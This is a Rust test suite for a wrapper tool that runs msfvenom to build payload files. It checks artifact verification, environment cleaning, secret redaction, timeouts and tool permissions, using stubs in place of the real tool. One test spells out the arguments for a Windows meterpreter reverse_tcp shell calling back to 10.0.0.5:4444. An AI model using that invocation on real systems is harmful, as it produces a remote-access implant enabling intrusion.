mod common;

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;
use std::process::Stdio;
use std::time::{Duration, Instant};

use common::{home, payload_args, pe_blob, recording_stub, sha256};
use serde_json::Value;

fn args_with(extra: &[&'static str]) -> Vec<&'static str> {
    let mut args = payload_args("cmd_sh");
    args.extend_from_slice(extra);
    args
}

#[test]
fn success_publishes_a_verified_artifact_with_clean_env() {
    let home = home();
    let blob = pe_blob(&home);
    home.stub(&recording_stub(&home, &blob));

    let (out, json) = home.json(&payload_args("windows_x64_exe"));
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );

    let artifact = &json["artifact"];
    let path = PathBuf::from(artifact["path"].as_str().unwrap());
    assert_eq!(
        path,
        fs::canonicalize(home.path.join("output/windows_x64_exe.exe")).unwrap()
    );
    let data = fs::read(&path).unwrap();
    assert_eq!(data, fs::read(&blob).unwrap());
    assert_eq!(artifact["bytes"], data.len());
    assert_eq!(artifact["sha256"], sha256(&data));
    assert_eq!(artifact["kind"], "PE");
    assert_eq!(
        json["argv"][0],
        fs::canonicalize(&home.bin).unwrap().to_str().unwrap()
    );
    assert_eq!(
        json["argv"].as_array().unwrap().last().unwrap(),
        "windows_x64_exe.exe"
    );

    let argv_text = home.read("argv.txt");
    let argv: Vec<&str> = argv_text.lines().collect();
    assert_eq!(
        argv,
        [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "-a",
            "x64",
            "LHOST=10.0.0.5",
            "LPORT=4444",
            "-f",
            "exe",
            "-o",
            "windows_x64_exe.exe"
        ]
    );

    let env = home.read("env.txt");
    assert!(
        !env.contains("THETUSTRAT_TEST_CANARY"),
        "env leaked:\n{env}"
    );
    assert!(
        env.contains(&format!("HOME={}\n", home.path.display())),
        "{env}"
    );
    let bin_dir = fs::canonicalize(home.bin.parent().unwrap()).unwrap();
    let expected_prefix = format!(
        "PATH={}:{}",
        bin_dir.display(),
        home.path.join("bin").display()
    );
    assert!(env.contains(&expected_prefix), "{env}");
    // Only the pinned tool directory and the non-writable system directories are allowed.
    let path_value = env
        .lines()
        .find_map(|line| line.strip_prefix("PATH="))
        .expect("PATH in the child environment");
    let entries: Vec<&str> = path_value.split(':').collect();
    assert_eq!(entries[0], bin_dir.to_string_lossy());
    assert_eq!(entries[1], home.path.join("bin").to_string_lossy());
    for entry in &entries[2..] {
        assert!(
            ["/usr/bin", "/bin", "/usr/sbin", "/sbin"].contains(entry),
            "unexpected PATH entry {entry}"
        );
    }

    let cwd = PathBuf::from(home.read("cwd.txt").trim());
    assert!(
        cwd.file_name()
            .unwrap()
            .to_string_lossy()
            .starts_with("thetustrat-"),
        "{}",
        cwd.display()
    );
    assert!(!cwd.starts_with(&home.path));
}

#[test]
fn empty_artifact_is_rejected_and_nothing_is_published() {
    let home = home();
    home.stub(r#"out=""; while [ $# -gt 0 ]; do if [ "$1" = "-o" ]; then out="$2"; fi; shift; done; : > "$out""#);

    let (out, json) = home.json(&payload_args("linux_x64_elf"));
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "verification_failed");
    assert_eq!(json["expected"], "len > 0");
    // Only the diagnostic copy may remain: nothing is ever published as an artifact.
    let entries: Vec<_> = fs::read_dir(home.path.join("output"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name())
        .collect();
    assert_eq!(entries, ["failures"]);
    assert_eq!(
        fs::read_dir(home.path.join("output/failures"))
            .unwrap()
            .count(),
        1
    );
}

#[test]
fn tool_failure_reports_exit_code_and_redacted_tail() {
    let home = home();
    home.stub(
        r#"echo "boom pass:hunter2" >&2; i=0; while [ $i -lt 100 ]; do echo "line $i" >&2; i=$((i+1)); done; exit 2"#,
    );

    let (out, json) = home.json(&args_with(&[]));
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "tool_failed");
    assert_eq!(json["tool"], "msfvenom");
    assert_eq!(json["exit"], 2);
    assert_eq!(json["truncated"], true);
    let tail = json["stderr_tail"].as_str().unwrap();
    assert_eq!(tail.lines().count(), 40);
    assert!(tail.ends_with("line 99"), "{tail}");
    assert!(!tail.contains("line 59"), "{tail}");
    assert!(!tail.contains("hunter2"), "{tail}");
}

#[test]
fn single_secret_in_stderr_is_redacted() {
    let home = home();
    home.stub(r#"echo "signing failed: KEY_PASS=hunter2 --ks-pass pass:hunter3" >&2; exit 3"#);

    let (_, json) = home.json(&args_with(&[]));
    assert_eq!(json["exit"], 3);
    let tail = json["stderr_tail"].as_str().unwrap();
    assert_eq!(
        tail,
        "signing failed: KEY_PASS=[REDACTED] --ks-pass [REDACTED]"
    );
    assert!(json["hint"].as_str().unwrap().contains("thetustrat doctor"));
}

#[test]
fn slow_tool_times_out() {
    let home = home();
    home.stub("/bin/sleep 30");

    let started = Instant::now();
    let (out, json) = home.json(&args_with(&["--timeout", "1"]));
    assert!(
        started.elapsed() < Duration::from_secs(15),
        "{:?}",
        started.elapsed()
    );
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "timeout");
    assert_eq!(json["tool"], "msfvenom");
    assert_eq!(json["secs"], 1);
    assert_eq!(json["normal_secs"], 10);
}

#[test]
fn timeout_kills_the_whole_process_group() {
    let home = home();
    let marker = format!("thetustrat-marker-{}", std::process::id());
    // sh -c with a simple command exec's it and drops the comment, so keep sh alive with a loop
    home.stub(&format!(
        r#"/bin/sh -c 'while /bin/sleep 60; do :; done # {marker}' & exit 0"#
    ));

    let child = home
        .command(&args_with(&["--timeout", "2"]))
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let pgrep = || {
        std::process::Command::new("/usr/bin/pgrep")
            .arg("-f")
            .arg(&marker)
            .output()
            .unwrap()
            .status
            .success()
    };

    let deadline = Instant::now() + Duration::from_millis(1500);
    while !pgrep() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
    }
    assert!(pgrep(), "orphan never appeared");

    let out = child.wait_with_output().unwrap();
    let json: Value = serde_json::from_slice(&out.stderr).unwrap();
    assert_eq!(json["code"], "timeout");

    let deadline = Instant::now() + Duration::from_secs(2);
    while pgrep() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
    }
    assert!(!pgrep(), "orphan survived the timeout");
}

#[test]
fn missing_tool_reports_an_executable_fix() {
    let home = home();

    let (out, json) = home.json(&args_with(&[]));
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "missing_tool");
    assert_eq!(json["tool"], "msfvenom");
    assert_eq!(json["fix"], "thetustrat doctor --fix msfvenom");
    assert!(json["need"]
        .as_str()
        .unwrap()
        .contains("tools/msfvenom/bin/msfvenom"));
}

#[test]
fn group_writable_tool_is_rejected() {
    let home = home();
    let blob = pe_blob(&home);
    home.stub(&recording_stub(&home, &blob));
    fs::set_permissions(&home.bin, fs::Permissions::from_mode(0o775)).unwrap();

    let (out, json) = home.json(&args_with(&[]));
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "missing_tool");
    assert!(json["need"]
        .as_str()
        .unwrap()
        .contains("writable by group/other"));
    assert!(!home.path.join("argv.txt").exists(), "tool must not run");
}
